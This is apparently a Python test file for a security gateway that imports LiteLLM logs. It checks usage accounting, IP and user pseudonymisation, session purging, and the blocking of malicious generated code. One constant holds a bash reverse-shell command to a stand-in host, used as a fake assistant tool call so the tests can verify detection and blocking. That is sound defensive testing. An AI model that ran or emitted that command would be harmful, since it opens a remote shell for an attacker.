"""What a LiteLLM log gives besides the intents: usage, network and Skill for the rules on stolen keys, malicious code in an answer, and no name. And what is deleted by itself."""
import copy
import json
import time

import pytest

from conversation_records import conversation_sessions, gateway_log_import
from inspection_runtime.state_store import Audit, db
from security_policies import generated_code_inspection
from tool_testing.places import TOOLS
from tool_testing.scenes.conversation_records import play  # noqa: F401 - fixtures
from tool_testing.scenes.security_policies import norms  # noqa: F401 - fixtures

RECS = [json.loads(x) for x in (TOOLS / "samples/intent/litellm-1.113.0.jsonl").read_text("utf-8").splitlines()]
REVERSE = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
events = lambda name: [e for e in Audit().read() if e["event"] == name]


def rec(cmd=None, tool="Bash", **more):
    r = copy.deepcopy(next(r for r in RECS if r["call_type"] == "acompletion"))
    calls = [{"id": "c9", "type": "function", "function": {"name": tool, "arguments": json.dumps(cmd if isinstance(cmd, dict) else {"command": cmd})}}] if cmd else None
    r["response"] = {"id": "x9", "choices": [{"message": {"role": "assistant", "content": "好", "tool_calls": calls}}]}
    return r | {"prompt_tokens": 900, "completion_tokens": 100, "requester_ip_address": "198.51.100.23", "model": "m-1"} | more


def test_usage_network_and_skill_are_kept_and_no_name(norms):
    r = rec({"skill": "pdf-tools"}, "Skill")
    r["metadata"]["user_api_key_alias"] = "zhang-san-laptop"
    assert gateway_log_import.take(norms, [r]) == {"已处理": 1}
    e = events("gateway_use")[-1]
    assert (e["tokens_in"], e["tokens_out"], e["network"], e["skills"]) == (900, 100, "198.51.100.0/24", ["pdf-tools"])
    log = Audit().path.read_text("utf-8")
    assert "zhang-san" not in log and "198.51.100.23" not in log and e["subject"].startswith("员工-") and e["agent"].startswith("密钥-")


def test_the_usage_that_the_plugin_sends_apart_in_enforce_mode(norms):
    u = {k: rec()[k] for k in ("prompt_tokens", "completion_tokens", "requester_ip_address", "startTime", "metadata")}
    assert gateway_log_import.take(norms, [{"usage": u}, {"usage": {}}]) == {"用量": 1, "无法使用：用量记录不完整": 1}
    assert events("gateway_use")[-1]["tokens_in"] == 900


def test_malicious_code_in_an_answer_is_recorded_and_withheld_when_switched_on(norms):
    got = gateway_log_import.decide(norms, rec(REVERSE))
    assert got["verdict"] != "block" and events("generated_code")[-1]["blocked"] is False
    got = gateway_log_import.decide(norms, rec(REVERSE, startTime=time.time()), "enforce")
    assert got["verdict"] == "block" and "203.0.113.9" not in json.dumps(got) + Audit().path.read_text("utf-8")
    assert gateway_log_import.decide(norms, rec("npm test", startTime=time.time() + 1), "enforce")["verdict"] != "block"
    n = len(events("generated_code"))
    gateway_log_import.take(norms, [rec(REVERSE, startTime=time.time() + 2)])
    assert len(events("generated_code")) == n + 1


def test_what_is_over_its_time_goes_with_the_next_request_and_without_an_analysis(norms):
    old = {"name": "x", "sessions": [{"day": 0, "steps": [{"say": "部署到 Vercel", "run": "vercel --prod", "out": "Error"}]}]}
    play(norms, old, user="old", start=time.time() - 100 * 86400)
    play(norms, old, user="new", start=time.time() - 86400)
    assert conversation_sessions.timeline("old", 3650) == [] and conversation_sessions.timeline("new", 3650)
    with db() as c:
        assert {r[0] for r in c.execute("SELECT user FROM sess")} == {"new"}
        assert all(not c.execute(f"SELECT 1 FROM {t} WHERE sess NOT IN (SELECT id FROM sess)").fetchall() for t in ("sess_heads", "sess_seen", "sess_calls"))
    assert conversation_sessions.purge(time.time() + 200 * 86400) and conversation_sessions.timeline("new", 3650) == []


def test_a_pseudonym_finds_the_person_only_for_a_step_that_works_on_them(norms):
    play(norms, {"name": "x", "sessions": [{"day": 1, "steps": [{"say": "部署到 Vercel", "run": "vercel --prod", "out": "Error"}]}]}, user="ann")
    assert conversation_sessions.person_of(conversation_sessions.pseudonym("ann")) == "ann"
    with pytest.raises(ValueError):
        conversation_sessions.person_of("员工-000000")


def test_an_empty_list_of_payment_addresses_is_no_pass():
    assert "没有配置" in generated_code_inspection.address_warning("0x52908400098527886E0F7030069857D2E4169EE7")
